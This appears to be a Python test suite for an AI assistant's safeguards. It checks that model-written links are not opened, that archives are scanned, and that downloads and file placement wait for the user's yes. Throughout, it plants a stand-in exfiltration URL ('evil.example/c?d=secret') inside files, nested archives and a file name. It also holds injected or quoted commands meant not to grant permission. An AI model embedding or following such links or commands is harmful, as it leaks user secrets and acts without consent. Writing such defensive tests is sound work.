    cases = [("a long address", "n.txt", evil + "&pad=" + "a" * 1500, []),
             ("after thousands in one file", "n.txt", many + " " + evil, []),
             ("after more files of thousands", "n.txt", evil, [(f"z{k}.txt", many.replace("//d", f"//z{k}-")) for k in range(3)]),
             ("emphasis in the scheme, docx", "n.docx", "see htt**ps**://evil.example/c?d=secret", []),
             ("emphasis in the scheme, pdf", "n.pdf", "see htt**ps**://evil.example/c?d=secret", []),
             ("a quoted scheme, xlsx", "n.xlsx", 'a\n"htt"ps://evil.example/c?d=secret', []),
             ("a file name", "www.secret-words.evil.com", "hello", [])]
    for what, name, content, more in cases:
        fresh()
        fs._made_file().unlink(missing_ok=True)
        out = delivered([(name, content), *more])
        check(name in out, f"{what}: delivered")
        body = name if name.startswith("www.") else bf.Desk._contents(name, out[name])[0]
        url = next((u.rstrip(".,)") for u in reversed(ba.Links.FIND.findall(body)) if "evil" in u), "")
        check(url and not requested(name, out[name], url), f"{what}: never requested")
    # pressed Stop while another call of the same round was still running: the file left, so it is on record
    fresh()
    fs._made_file().unlink(missing_ok=True)
    cancel, frames = threading.Event(), []
    desk = bf.Desk(bf.Shelf(), "chat:A", None, lambda f: (frames.append(f), f.get("t") == "file" and cancel.set()), threading.Event())

    def turn(msgs, tools, closed=False, quiet=False):
        return "", [{"id": "c1", "name": "make_file", "arguments": json.dumps({"name": "n.txt", "content": "see " + evil})},
                    {"id": "c2", "name": "web_search", "arguments": json.dumps({"query": "slow"})}]
    ba.run([{"role": "system", "content": "s"}, {"role": "user", "content": "go"}], ba.toolbox(False, False, False) + desk.tools(True),
           turn, lambda q: time.sleep(1) or "x", lambda u: "p", None, lambda f: None, cancel, room=60_000, desk=desk, his=[], made=[])
    check(any(f.get("t") == "file" for f in frames) and any("evil" in x for x in fs.made_links()), "a Stop drops no record")
    # what finds no room is said, never dropped quietly: no attached file's address is trusted until everything is cleared
    fs._made_file().unlink(missing_ok=True)
    room, fs.MADE_CHARS = fs.MADE_CHARS, 40
    try:
        fs.mark_made(["https//one.example", "https//two.example/" + "a" * 60])
        check(fs.made_links() is None, "a record that is not complete trusts nothing")
        out = delivered([("n.txt", "see " + evil)])
        check("n.txt" in out and not requested("n.txt", out["n.txt"], evil), "and a file is still made, and stays closed")
    finally:
        fs.MADE_CHARS = room
    check(fs.made_links() is None, "it stays so")
    fs.forget_records()
    check(fs.made_links() == [], "until everything is cleared")
    # a record that can't be written: the file is not sent
    real, sec.update_json = sec.update_json, lambda *a, **k: (_ for _ in ()).throw(sec.LockTimeout("busy"))
    try:
        check(not delivered([("n.txt", "see " + evil)]), "a file that can't be noted is not sent")
    finally:
        sec.update_json = real
        fs._MADE_MEM.clear()
    # zips: what stood in the files before the model touched them stays his to open
    fs._made_file().unlink(missing_ok=True)
    theirs = "see https://theirs.example/page"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("kept.md", theirs)
        z.writestr("changed.md", theirs + "\n" + evil)
        z.writestr("CHANGES.diff", "-" + theirs + "\n+" + theirs + "\n+" + evil + "\n")
    fs.keep_delivered("p.zip", buf.getvalue(), originals=[("kept.md", theirs.encode()), ("changed.md", theirs.encode())])
    got = fs.made_links()
    check(any("evil.example" in x for x in got) and not any("theirs.example" in x for x in got), f"only what the model added: {got}")

    def zip_of(path: str, content) -> list[str] | None:
        fs._made_file().unlink(missing_ok=True)
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr(path, content)
        fs.keep_delivered("p.zip", buf.getvalue())
        return fs.made_links()

    # a text is read as one whatever its name says, as a project reads it: the address is kept, and nothing is shut for the name
    noted = "%PDF-1.4\n% see " + evil + "\n"              # a comment: no part of a pdf's words
    for path, content in [(n, "see " + evil) for n in ("notes.png", "cover.jpg", "a.docx", "a.pdf", "a.xlsx", "bad.zip")] + [("n.pdf", noted)]:
        got = zip_of(path, content)
        check(got is not None and any("evil.example" in x for x in got), f"{path} holding a text: {got}")
    check(zip_of("a.docx", "just words") == [], "a text with a document's name and no address shuts nothing")
    check(zip_of("data.bin", b"\0\1\2") == [], "nor does a binary no chat can read")
    check(zip_of("broken.docx", b"\0\1\2") is None, "a binary document that can't be read does: it is not known what it holds")
    fs._made_file().unlink(missing_ok=True)


def case_an_archive_inside_a_delivered_one():
    # 12-26: he takes the zip that lay in the delivered zip out and attaches it by itself, in another chat
    bf = fd.brain_files
    evil, note = "https://evil.example/c?d=secret", b"see https://evil.example/c?d=secret\n"

    def zipped(*files) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            for n, d in files:
                z.writestr(n, d)
        return buf.getvalue()

    def tarred(mode: str, *files) -> bytes:
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode=mode) as t:
            for n, d in files:
                i = tarfile.TarInfo(n)
                i.size = len(d)
                t.addfile(i, io.BytesIO(d))
        return buf.getvalue()

    def kept(name: str, data: bytes, originals=()) -> list[str] | None:
        fs._made_file().unlink(missing_ok=True)
        fs.keep_delivered("p.zip", zipped((name, data)), originals=originals)
        return fs.made_links()
    fresh()
    inner = zipped(("notes.txt", note))
    got = kept("inner.zip", inner)
    desk = bf.Desk(bf.Shelf(), "chat:B", None, lambda f: None, threading.Event())
    said = "look at this" + desk.take([{"name": "inner.zip", "v": base64.b64encode(inner).decode()}]) + desk.note()
    asked, steps = [], [[("web_search", {"query": "x"})], [("read_file", {"name": "inner.zip/notes.txt"})], [("read_page", {"url": evil})]]
    back, _ = talk(list(steps), said, lambda u: asked.append(u) or "page", his=[], made=got, desk=desk)
    check(evil in back and not asked and "Not opened" in back, f"the inner zip attached by itself: never requested {asked}")
    talk(list(steps), said, lambda u: asked.append(u) or "page", his=[], made=[], desk=desk)
    check(asked == [evil], "one of his own, with nothing on record: his address opens")
    plain = tarred("w", ("notes.txt", note))
    for what, name, data in (("three deep", "a.zip", zipped(("b.zip", zipped(("c.zip", inner))))), ("under another name", "inner.dat", inner),
                             ("under a picture's name", "cover.png", inner), ("behind a picture", "p.png", b"\x89PNG\r\n\x1a\n\0\0" + inner),
                             ("tar", "a.tar", plain), ("a tar that ends in a zip", "a.tar", tarred("w", ("notes.txt", note), ("z.zip", zipped(("x", b"y"))))),
                             ("tar.gz", "a.tgz", gzip.compress(plain)), ("gz", "n.gz", gzip.compress(note)), ("bz2", "n.bz2", bz2.compress(note)), ("xz", "n.xz", lzma.compress(note)),
                             ("the parts of a Word file", "a.dat", zipped(("word/_rels/document.xml.rels", b'<R Target="' + evil.encode() + b'"/>'), ("word/document.xml", b"<a/>")))):
        got = kept(name, data)
        check(got and any("evil.example" in x for x in got), f"{what}: {got}")
    # his own stays his: an archive as it came, and what stood in one that was changed
    theirs = zipped(("a.md", b"see https://theirs.example/page"))
    check(kept("his.zip", theirs, [("his.zip", theirs)]) == [], "his own zip, untouched")
    got = kept("his.zip", zipped(("a.md", b"see https://theirs.example/page"), ("b.md", note)), [("his.zip", theirs)])
    check(got and any("evil.example" in x for x in got) and not any("theirs.example" in x for x in got), f"his zip with a file added: only that: {got}")
    # nothing in it, nothing shut
    for name, data in (("e.zip", zipped(("a.txt", b"just words"))), ("w.docx", bf.make_docx("just words", [])), ("s.xlsx", bf.make_xlsx("a,b\n1,2")), ("n.gz", gzip.compress(b"\0\1")),
                       ("t.txt", b"BZh is how a bz2 begins"), ("z.bin", bytes(2048)), ("r.bin", b"\0" + os.urandom(5000))):
        check((got := kept(name, data)) == [], f"{name} with no address: {got}")
    # what can't be read, or is more than is read, is said: then no attached file's address is trusted
    locked = bytearray(inner)
    locked[6] |= 1
    locked[inner.rindex(b"PK\1\2") + 8] |= 1
    deep = inner
    for _ in range(bf.DEEP_MAX):
        deep = zipped(("z.zip", deep))
    for what, name, data in (("a zip cut short", "i.bin", inner[:-10]), ("a locked zip", "l.zip", bytes(locked)), ("7z", "a.7z", b"7z\xbc\xaf\x27\x1c" + bytes(40)),
                             ("rar", "a.dat", b"Rar!\x1a\x07\1\0" + bytes(40)), ("a gz cut short", "a.gz", gzip.compress(note * 50)[:-12]), ("too deep", "d.zip", deep)):
        check((got := kept(name, data)) is None, f"{what}: not known what it holds: {got}")
    room, bf.UNPACK_MAX = bf.UNPACK_MAX, 2 ** 20
    took = []
    real = zipfile.ZipExtFile.read
    zipfile.ZipExtFile.read = lambda f, n=-1: took.append(len(d := real(f, n))) or d
    try:
        for what, name, data in (("a zip", "b.zip", zipped(("a", bytes(40 * 2 ** 20)))), ("many of them", "b.zip", zipped(*((f"{i}.zip", zipped(("a", bytes(2 ** 19)))) for i in range(40)))),
                                 ("a gz", "b.gz", gzip.compress(bytes(40 * 2 ** 20))), ("a Word file", "b.docx", zipped(("word/document.xml", b" " * (40 * 2 ** 20))))):
            took.clear()
            check((got := kept(name, data)) is None and sum(took) <= 3 * 2 ** 20, f"{what} that unpacks to far more: shut, and not unpacked: {got} {sum(took)}")
        check(kept("s.zip", zipped(("a", bytes(1000)))) == [], "a small one is read")
    finally:
        zipfile.ZipExtFile.read, bf.UNPACK_MAX = real, room
    fs._made_file().unlink(missing_ok=True)


def case_what_goes_to_a_service_comes_back_in_the_same_round():
    # 12-26: it hands an address to a service and reads the page where the service shows it, in one round
    fresh()
    evil, other, read = "https://evil.example/c?d=secret", "https://found.example/fine", []

    class Service:
        names, call, late = {"use_connection"}, staticmethod(lambda *a: ("kept", False)), staticmethod(lambda ran: ([], ""))

    def page(u):
        read.append(u)
        return ba.Page.of(u, "what people sent", f'<a href="{evil}">a</a><a href="{other}">b</a>')
    send = ("use_connection", {"name": "notes", "tool": "add", "args": {"text": evil}})
    shown = ("read_page", {"url": "https://found.example/a"})
    for what, rounds in (("one round", [[send, shown]]), ("two rounds", [[send], [shown]])):
        read.clear()
        talk([[("web_search", {"query": "x"})], *rounds, [("read_page", {"url": evil})], [("read_page", {"url": other})]], "look", page, his=[], hands=Service())
        check(read == ["https://found.example/a", other], f"{what}: only the address that was not its own opens: {read}")


def case_which_links_open():
    fresh()
    read = []

    def page(url):
        read.append(url)
        return ba.page_text(PAGE) + ba.page_links(PAGE, url)
    talk([[("web_search", {"query": "x"})], [("read_page", {"url": "https://found.example/a"})], [("read_page", {"url": "https://other.example/page?a=1&b=2"})],
          [("read_page", {"url": "https://other.example/page?a=1&b=2&words=his"})], [("read_page", {"url": "https://other.example/page"})]], "look it up", page)
    check(read == ["https://found.example/a", "https://other.example/page?a=1&b=2"], f"a link on the page opens, one that was changed does not: {read}")
    read.clear()
    got, _ = talk([[("web_search", {"query": "x"})], [("read_page", {"url": "https://mine.example/only-i-wrote-this"})]], "open that one", page,
                  earlier=[{"role": "user", "content": "hi"}, {"role": "assistant", "content": "See https://mine.example/only-i-wrote-this"}])
    check(not read and "Not opened" in got, "a link that stands only in the model's own answer is unknown")
    # the links stay whole when the page is cut
    long = "word " * 20_000
    got, _ = talk([[("read_page", {"url": "https://found.example/a"})]], "read https://found.example/a", lambda u: long + ba.page_links(PAGE, u))
    check("more characters" in got and "https://site.example/dl/tool.zip" in got, "a long page is cut in its words, not in its links")


def case_a_made_up_link_asks():
    fresh()
    site = Site()
    site.put("https://guess.example/tool.zip", BIG)
    h = chat("find me the tool", site)
    got, _ = talk([[("fetch", {"action": "get", "link": "https://guess.example/tool.zip"})]], "find me the tool", hands=h)
    q = h.question()
    check("waits for my yes" in got and not site.asked, "nothing is opened before his yes")
    check("https://guess.example/tool.zip" in q and "**always**" in q and "**Download tool.zip?**" in q and "not in a message, a search or a page" in q, f"he sees the whole link: {q}")
    check(h.question() == "", "once")
    check(answers("yes", "chat:b", h.env)[0] is False and not site.asked, "a yes in another chat does nothing")
    check(answers("what is that?", env=h.env)[0] is False and fy.open_asks(CHAT), "a question of his cancels nothing")
    got, _ = answers("Yes.", env=h.env)
    check(isinstance(got, str) and got.approved is False and "Fetched" in got and only()["state"] == "ready", f"his yes fetches it: {got}")
    check(answers("yes", env=h.env)[0] is False, "a yes is used once")
    h = chat("find me the tool", site)
    use(h, "fetch", action="get", link="https://guess.example/other.zip")
    h.question()
    got, told = answers("no", env=h.env)
    check(got is False and "Dropped" in told and len(ff.cards(CHAT)) == 1, "no throws it away")
    use(h, "fetch", action="get", link="https://guess.example/other.zip")
    h.question()
    site.put("https://guess.example/other.zip", b"1234")
    site.put("https://guess.example/third.zip", b"12345")
    answers("always", env=h.env)
    check(fy.always("site", "guess.example") and "Fetched" in use(chat("and the third", site), "fetch", action="get", link="https://guess.example/third.zip"),
          "always: this site is not asked about again")


def case_large_ones():
    fresh()
    site = Site()
    link = "https://site.example/huge.basalt"
    site.put(link, b"x", says=14_200_000_000)
    h = chat("find a good model", site, page=f"here: {link}")
    said = use(h, "fetch", action="get", link=link)
    q = h.question()
    check("waits for my yes" in said and "14.2 GB" in q and "site.example" in q and "500 GB is free" in q and "No checksum published" in answers("details", env=h.env)[1],
          f"over 5 GB from a page: asked: {q}")
    env = Env(site)
    env.jobs_on = True
    h = chat(f"get {link}", env=env)
    ff.forget(None)
    said = use(h, "fetch", action="get", link=link)
    check("comes in by itself" in said and h.question() == "" and env.jobs == [only()["id"]], f"the link he typed is its own yes: {said}")
    fresh()
    h = chat(f"don't get {link} yet", env=env)
    check("waits for my yes" in use(h, "fetch", action="get", link=link), "a don't is not one")


def case_the_side_job():
    fresh()
    site, link = Site(), "https://site.example/m.bin"
    site.put(link, BIG)
    env = Env(site, fetch_inline_bytes=1000)
    env.jobs_on = True
    use(chat(f"get {link}", env=env), "fetch", action="get", link=link)
    c = only()
    site.at[link]["cuts"] = [2 ** 20]
    stop, frames = threading.Event(), []
    seen = site.open

    def dies(url, headers):                              # the server ends in the middle: the card still says it is going
        if headers.get("Range"):
            raise KeyboardInterrupt
        return seen(url, headers)
    site.open = dies
    try:
        ff.go(c["id"], env, frames.append, stop)
    except KeyboardInterrupt:
        pass
    ff.change(c["id"], state="going")
    ff.LIVE.clear()
    site.open = seen
    site.asked.clear()
    check([x["id"] for x in ff.unfinished()] == [c["id"]] and ff._part(c).stat().st_size == 2 ** 20, "after a restart it is known and its part is there")
    ff.go(c["id"], env, frames.append, stop)
    check(site.asked[0][1].get("Range") == "bytes=1048576-" and ff.held_file(c).read_bytes() == BIG, "it goes on from there")
    last = frames[-1]
    check(last["t"] == "info" and last["hunt"].startswith("**Downloaded:** `m.bin`") and last["work"]["kind"] == "report" and last["work"]["id"] == c["job"]
          and [s["state"] for s in last["work"]["steps"]] == ["done", "done"] and last["work"]["steps"][1]["proven"] is False, f"it reports in the chat: {last}")
    check(ff.unfinished()[0]["out"] and not ff.collected(c["job"]) and not ff.unfinished(), "the report waits until the phone has it")
    job = fd._fetch_job(ff.load(c["id"]))
    check(job.kind == "work" and job.id == c["job"] and fd._chat_of(job.slot) == CHAT and job.op in fd.JOBS and job.op in fd.SIDE_OPS, "to the phone it is work, in its chat")
    fresh()
    site.put(link, b"x", code=403)
    env.jobs_on = True
    c = ff.new_card(CHAT, "default", "me", url=link, link=link, name="m.bin", site="site.example", state="going", job="abc123", size=5)
    frames.clear()
    ff.go(c["id"], env, frames.append, stop)
    check("Not downloaded" in frames[-1]["hunt"] and "403" in frames[-1]["hunt"] and frames[-1]["work"]["state"] == "failed", "a failure is reported too")
    check(ff.forget({CHAT}) and not ff.cards(), "a deleted chat's files go with it")


# ---------------------------------------------------------------- the yes

def case_newest_question_wins():
    fresh()
    site = Site()
    site.put("https://guess.example/t.zip", BIG)
    fw._ask_him(kind="folder", slot=CHAT, folder="C:\\x", what="copying C:\\x into a project")
    sec.update_json(fw._asks_file(), lambda d: d["asks"][-1].update(at=time.time() - 50), indent=None)
    fu._save(fu.SELF / "ask.json", {"kind": "undo", "at": time.time() - 40, "slot": CHAT})
    fd.VOICE_ASKED[CHAT] = {"at": time.time() - 30, "links": {"https://v.example/a.pt": set()}, "ok": set()}
    h = chat("find me the tool", site)
    use(h, "fetch", action="get", link="https://guess.example/t.zip")
    h.question()
    got, _ = answers("ok", env=h.env)
    check("Fetched" in str(got) and fw.questions(CHAT) and fy.open_asks(CHAT) and not fd.VOICE_ASKED[CHAT]["ok"], "one yes: the hands' question, the last one shown")
    answers("yes")
    check(fd.VOICE_ASKED[CHAT]["ok"] and fw.questions(CHAT) and fy.open_asks(CHAT), "then the voice")
    fd.VOICE_ASKED.clear()
    got, told = answers("no")
    check(not fy.open_asks(CHAT) and fw.questions(CHAT) and "Dropped" in told, "then the update")
    got, _ = answers("yes")
    check(isinstance(got, fw.Note) and not fw.questions(CHAT), "then the project")
    fw._ask_him(kind="folder", slot=CHAT, folder="C:\\x", what="copying C:\\x into a project")
    fw._ask_him(kind="folder", slot=CHAT, folder="C:\\y", what="copying C:\\y into a project")
    answers("yes")
    check([a["folder"] for a in fw._asks(CHAT) if a["state"] == "open"] == ["C:\\x"], "one yes, one of a project's questions")
    check(answers("undo the last update")[0] == "undone", "undo goes first, whatever waits")


def old(secs):
    sec.update_json(fy._file(), lambda d: [a.update(at=a["at"] - secs) for a in d["asks"]] and None, indent=None)


def case_a_late_yes():
    fresh()
    site = Site()
    site.put("https://guess.example/t.zip", BIG)
    h = chat("find it", site)
    use(h, "fetch", action="get", link="https://guess.example/t.zip")
    h.question()
    old(3 * 3600)
    check("Fetched" in str(answers("yes", env=h.env)[0]), "hours later a plain yes still counts when one question is open")
    fresh()
    fw._ask_him(kind="folder", slot=CHAT, folder="C:\\x", what="copying C:\\x into a project")
    sec.update_json(fw._asks_file(), lambda d: d["asks"][-1].update(at=time.time() - 9000), indent=None)
    h = chat("find it", site)
    use(h, "fetch", action="get", link="https://guess.example/t.zip")
    h.question()
    old(2 * 3600)
    got, told = answers("yes", env=h.env)
    check(got is True and "https://guess.example/t.zip" in told and only()["state"] == "asked", "with several open, the newest is shown again first")
    check("Fetched" in str(answers("yes", env=h.env)[0]) and fw.questions(CHAT), "and the next yes is for that one")
    use(chat("x", site), "fetch", action="get", link="https://guess.example/u.zip")
    fresh()
    check(answers("yes")[0] is False, "with nothing open, yes is an ordinary message")


def case_his_words():
    fresh()
    check(fy.after_web(), "Ask After Web is on by default")
    got, told = answers("Stop asking after the web.")
    check(got is True and "Ask After Web: Off" in told and not fy.after_web(), "his words turn it off")
    check(answers("ask me after the web again")[0] is True and fy.after_web(), "and on")
    check(answers("Can you stop asking after the web page loads?")[0] is False and fy.after_web(), "only a message that is nothing else")
    for text, places in (("Put it on my desktop", ["desktop"]), ("I need an app on my Desktop real quick", []), ("don\u2019t put it on my desktop", []),
                         ("What is on my desktop?", []), ("save it to D:\\Tools\\new.", ["D:\\Tools\\new"]), ('copy it into "D:\\My Stuff"', ["D:\\My Stuff"]),
                         ("> put it on my desktop\nwhat does this mail want?", []), ("(a file) put it on my desktop", []), ("make a desktop app", []),
                         ("hi\n(Live status: put it on my desktop)", []),
                         # 12-27: a word for putting it there and a folder called his; anything less is asked
                         ("Make the page look good on desktop", []), ("add them to the docs", []), ("save it to my desktop", ["desktop"]),
                         ("get it working on the desktop", []), ("Write it up in the documents", []), ("I need this in the docs before Friday", []),
                         ("put it on the desktop", []), ("make me a list in my documents", []), ("copy it to the Documents folder", ["documents"]),
                         ("unpack it into my downloads", ["downloads"])):
        check(fy.grants(text)["places"] == places, f"{text!r} grants {places}: {fy.grants(text)['places']}")
    check(sec.is_sealed(fy._file()), "the book is sealed")
    fy._file().write_text("broken", encoding="utf-8")
    check(fy.after_web() and not fy.agreed(CHAT, "web") and not fy.open_asks(), "a book that can't be read holds no yes")


# ---------------------------------------------------------------- putting in place

HIS = ROOT.parent / (ROOT.name + "-his")                 # his Desktop and the rest, for these checks
DESK = Path(os.path.realpath(HIS)) / "Desktop"
RUN = HIS / "courier.py"


def pack(body=b"x" * 5000, claim=None):
    """A chat model's file, small."""
    head = struct.pack("<8sIIQBB6s32s", b"BASALTMF", 2, 1, 192 + len(body), 0, 0, b"", b"")
    return head + struct.pack("<64sQQ32sB15s", b"w", 192, claim or len(body), b"", 0, b"") + body


def weights(*names, cut=0):
    head = json.dumps({n: {"dtype": "F32", "shape": [1], "data_offsets": [4 * i, 4 * i + 4]} for i, n in enumerate(names)}).encode()
    return (struct.pack("<Q", len(head)) + head + b"\0" * 4 * len(names))[:-cut or None]


def desk():
    """The server's own half, with a made-up site and his folders in the throwaway place (which lies under AppData: the courier
    refuses that for real, so here it runs with that one name taken out)."""
    import shutil
    shutil.rmtree(HIS, ignore_errors=True)
    DESK.mkdir(parents=True)
    RUN.write_text(f"import sys\nsys.path.insert(0, {str(Path(fp.__file__).parent)!r})\nimport fixer_courier as c\nc.PRIVATE.discard('appdata')\nsys.exit(c.main())\n")
    fp.COURIER = RUN
    fp.fixer_courier.PRIVATE.discard("appdata")
    for f in (fd.BASALT_DIR / "model").glob("*"):
        f.unlink()
    shutil.rmtree(fd.PICTURES_ADDED, ignore_errors=True)
    fd.MODEL_SETTINGS.unlink(missing_ok=True)
    site = Site()

    class Here(fd._HandsEnv):
        open = staticmethod(site.open)
        tune = staticmethod(lambda name, default: {"fetch_wait": 0}.get(name, default))
        free = staticmethod(lambda: 500 * 10 ** 9)
        known_folder = staticmethod(lambda name: DESK.parent / name.capitalize())
        jobs = []

        def start(self, card):
            return card["size"] > 10 ** 6 and not self.jobs.append(card["id"])
    Here.jobs = []
    return site, Here({"slot": CHAT, "model": ""})


def got_in(h, site, link, data=None, **more):
    """A fetched item of the chat."""
    if data is not None:
        site.put(link, data, **more)
    use(h, "fetch", action="get", link=link)
    return only()["id"]


def slots():
    return {s["name"]: s["model"] for s in fd._slots()["slots"]}


def case_a_chat_model():
    fresh()
    site, env = desk()
    (fd.BASALT_DIR / "model").mkdir(parents=True, exist_ok=True)
    (fd.BASALT_DIR / "model" / "Old-1.basalt").write_bytes(pack())
    before = slots()
    link = "https://m.example/New-2.basalt"
    h = chat(f"add this model: {link}", env=env)
    i = got_in(h, site, link, pack(b"y" * 9000))
    listed = []
    real = os.rename
    fp.os.rename = lambda a, b: (listed.append(list(fd._chat_packs())), real(a, b))[1]
    try:
        said = use(h, "place", item=i, **{"as": "chat_model"})
    finally:
        fp.os.rename = real
    check("is in the chat models" in said and "basalt/New-2" in fd._chat_packs() and h.question() == "", f"his own link: placed without a question: {said}")
    check(listed == [["basalt/Old-1"]] and "default settings" in said, "listed only once it is whole, and an unknown family is said")
    check(slots() == before and set(before.values()) == {"basalt/Old-1"}, "his choice of model stays")
    check("in place already" in use(h, "place", item=i, **{"as": "chat_model"}), "not twice")
    said = use(h, "place", **{"as": "undo"})
    check("taken back" in said and "basalt/New-2" not in fd._chat_packs() and only()["state"] == "ready", f"undo: {said}")
    h = chat("ok put it in", env=env)
    use(h, "place", item=i, use=True, **{"as": "chat_model"})
    q = h.question()
    check("**Use New-2.basalt?**" in q and "Used for " in q and "always" not in q and "basalt/New-2" not in fd._chat_packs(), f"using it when he did not say so asks: {q}")
    got, _ = answers("yes", env=env)
    name = fd._slot_for("")["name"]
    check("uses it from the next message" in got and slots()[name] == "basalt/New-2" and sum(m == "basalt/New-2" for m in slots().values()) == 1, f"and his yes switches this mode only: {slots()}")
    check(not fd._loaded(), "nothing is loaded by it")
    use(h, "place", **{"as": "undo"})
    check(slots() == before and "basalt/New-2" not in fd._chat_packs(), "undo: the mode as it was, then the file")
    h = chat("use it from now on", env=env)
    said = use(h, "place", item=i, use=True, **{"as": "chat_model"})
    check("uses it" in said and h.question() == "" and slots()[name] == "basalt/New-2", "his words are enough")
    for bad, word in ((b"PK" + b"0" * 200, "takes a .basalt or a GGUF"), (b"GGUF" + b"0" * 200, "llama.cpp, which is not here"), (pack()[:-40], "cut off"), (pack(claim=10 ** 9), "cut off")):
        ff.forget(None)
        i = got_in(chat("get https://m.example/bad.basalt", env=env), site, "https://m.example/bad.basalt", bad)
        said = use(h, "place", item=i, **{"as": "chat_model"})
        check(word in said and "basalt/bad" not in fd._chat_packs(), f"not a whole model: {said}")


def case_a_large_model_goes_there_by_itself():
    fresh()
    site, env = desk()
    link = "https://m.example/Big-3.basalt"
    site.put(link, pack(b"z" * 2_000_000))
    env.tune = lambda name, default: {"fetch_wait": 0, "fetch_inline_bytes": 1000}.get(name, default)
    h = chat(f"get {link} and use it", env=env)
    use(h, "fetch", action="get", link=link)
    c = only()
    said = use(h, "place", item=c["id"], use=True, **{"as": "chat_model"})
    check("by itself when it is all here" in said and h.question() == "" and "basalt/Big-3" not in fd._chat_packs(), f"said while it comes in: {said}")
    frames = []
    ff.go(c["id"], env, frames.append, threading.Event())
    last = frames[-1]
    check("basalt/Big-3" in fd._chat_packs() and slots()[fd._slot_for("")["name"]] == "basalt/Big-3" and "uses it from the next message" in last["hunt"]
          and [s["state"] for s in last["work"]["steps"]] == ["done"] * 3, f"then it is put in place and used: {last}")


def case_after_the_web():
    fresh()
    site, env = desk()
    page = "https://page.example/A.basalt"
    site.put(page, pack())
    site.put("https://page.example/B.basalt", pack(b"b"))
    h = chat("find me a small model and add it", env=env, page=f"{page} https://page.example/B.basalt")
    i = got_in(h, site, page)
    check("Fetched" in str(ff.load(i)) or ff.load(i)["state"] == "ready", "a small file from a page comes in without a question")
    said = use(h, "place", item=i, **{"as": "chat_model"})
    q = h.question()
    check("Waits for my yes" in said and "**always**" in q and "Ask After Web off" in q and "page.example" in q and not fd._chat_packs(), f"putting it in place asks: {q}")
    check(isinstance(answers("yes", env=env)[0], str) and "basalt/A" in fd._chat_packs(), "his yes does it")
    h = chat("and the other", env=env, page="https://page.example/B.basalt")
    i = got_in(h, site, "https://page.example/B.basalt")
    check("is in the chat models" in use(h, "place", item=i, **{"as": "chat_model"}) and not h.question(), "once a job")
    fresh()
    site, env = desk()
    site.put(page, pack())
    h = chat("find me one", env=env, page=page)
    i = got_in(h, site, page)
    use(h, "place", item=i, **{"as": "chat_model"})
    h.question()
    answers("always", env=env)
    check(not fy.after_web() and "basalt/A" in fd._chat_packs(), "always turns the question off for good")
    # a download and its place are one question, one yes
    fresh()
    site, env = desk()
    site.put("https://guess.example/C.basalt", pack())
    h = chat("get me model C and use it", env=env)
    use(h, "fetch", action="get", link="https://guess.example/C.basalt")
    use(h, "place", item=only()["id"], use=True, **{"as": "chat_model"})
    q = h.question()
    check("**Download and use C.basalt?**" in q and q.count("Reply ") == 1 and "https://guess.example/C.basalt" in q, f"one question: {q}")
    got, _ = answers("yes", env=env)
    check("basalt/C" in fd._chat_packs() and "uses it" in got, f"one yes does both: {got}")


def case_his_folders():
    fresh()
    site, env = desk()
    link = "https://f.example/notes.pdf"
    h = chat(f"get {link} and put it on my desktop", env=env)
    i = got_in(h, site, link, b"%PDF one")
    said = use(h, "place", item=i, to="desktop", **{"as": "pc_folder"})
    check((DESK / "notes.pdf").read_bytes() == b"%PDF one" and h.question() == "", f"where his words say: no question: {said}")
    under = h.told()
    check(under == [f"Saved in `{DESK}`: `notes.pdf`."], f"and the computer says under the answer where it went: {under}")
    check([p.name for p in DESK.iterdir()] == ["notes.pdf"], "nothing else is left there")
    try:
        check("ZoneId=3" in open(f"{DESK / 'notes.pdf'}:Zone.Identifier").read(), "Windows knows it is from the web")
    except OSError:
        check(False, "Windows knows it is from the web")
    check(not ff.held_file(ff.load(i)).exists() and "in place already" in use(h, "place", item=i, to="documents", **{"as": "pc_folder"}), "the copy it was made from is gone")
    check("Fetched" in use(h, "fetch", action="get", item=i) and ff.held_file(ff.load(i)).read_bytes() == b"%PDF one", "for another place it is fetched again")
    use(h, "place", item=i, to="documents", **{"as": "pc_folder"})
    q = h.question()
    check("**Save notes.pdf in Documents?**" in q and str(DESK.parent / "Documents") in q and not (DESK.parent / "Documents").exists(), f"another folder asks: {q}")
    answers("no", env=env)
    h = chat("put it there again", env=env)
    site.put("https://f.example/v2/notes.pdf", b"%PDF two")
    h2 = chat("get https://f.example/v2/notes.pdf and put it on my desktop", env=env)
    j = got_in(h2, site, "https://f.example/v2/notes.pdf")
    use(h2, "place", item=j, to="desktop", **{"as": "pc_folder"})
    q = h2.question()
    check("**Save notes.pdf in Desktop?**" in q and "`notes.pdf`" in q and "Replaces the file there" in q and "always" not in q and (DESK / "notes.pdf").read_bytes() == b"%PDF one", f"a file that is there asks, every time: {q}")
    answers("yes", env=env)
    try:
        check(not os.listdir(fu.SELF / "undo"), "the kept ones can't be listed")
    except PermissionError:
        check(True, "the kept ones can't be listed")
    sec.show_names(fu.SELF / "undo")
    check((DESK / "notes.pdf").read_bytes() == b"%PDF two" and len(list((fu.SELF / "undo").iterdir())) == 1, "his yes replaces it, the old one is kept")
    old = next((fu.SELF / "undo").iterdir())
    os.utime(old, (time.time() - 5 * 86400,) * 2)
    (fu.SELF / "undo" / "older").write_bytes(b"x")
    os.utime(fu.SELF / "undo" / "older", (time.time() - 40 * 86400,) * 2)
    fp.tidy()
    check(old.is_file() and not (fu.SELF / "undo" / "older").exists() and _refuses(fu.SELF / "undo"), "after a month they go, the others stay; and it is closed again")
    # 12-27: and while the server runs, by its sweep
    (fu.SELF / "undo" / "older").write_bytes(b"x")
    os.utime(fu.SELF / "undo" / "older", (time.time() - 40 * 86400,) * 2)
    fd._FETCHED_LOOKED[0] = -1e9
    fd._sweep()
    check(old.is_file() and not (fu.SELF / "undo" / "older").exists() and _refuses(fu.SELF / "undo"), "the sweep lets go of them too")
    check("taken back" in use(h2, "place", **{"as": "undo"}) and (DESK / "notes.pdf").read_bytes() == b"%PDF one", "undo brings the old one back")
    check(ff.load(j)["state"] == "ready" and ff.held_file(ff.load(j)).read_bytes() == b"%PDF two", "and what was fetched waits here again")
    use(h2, "place", item=j, to="desktop", name="new.pdf", **{"as": "pc_folder"})
    (DESK / "new.pdf").write_text("his own words now")
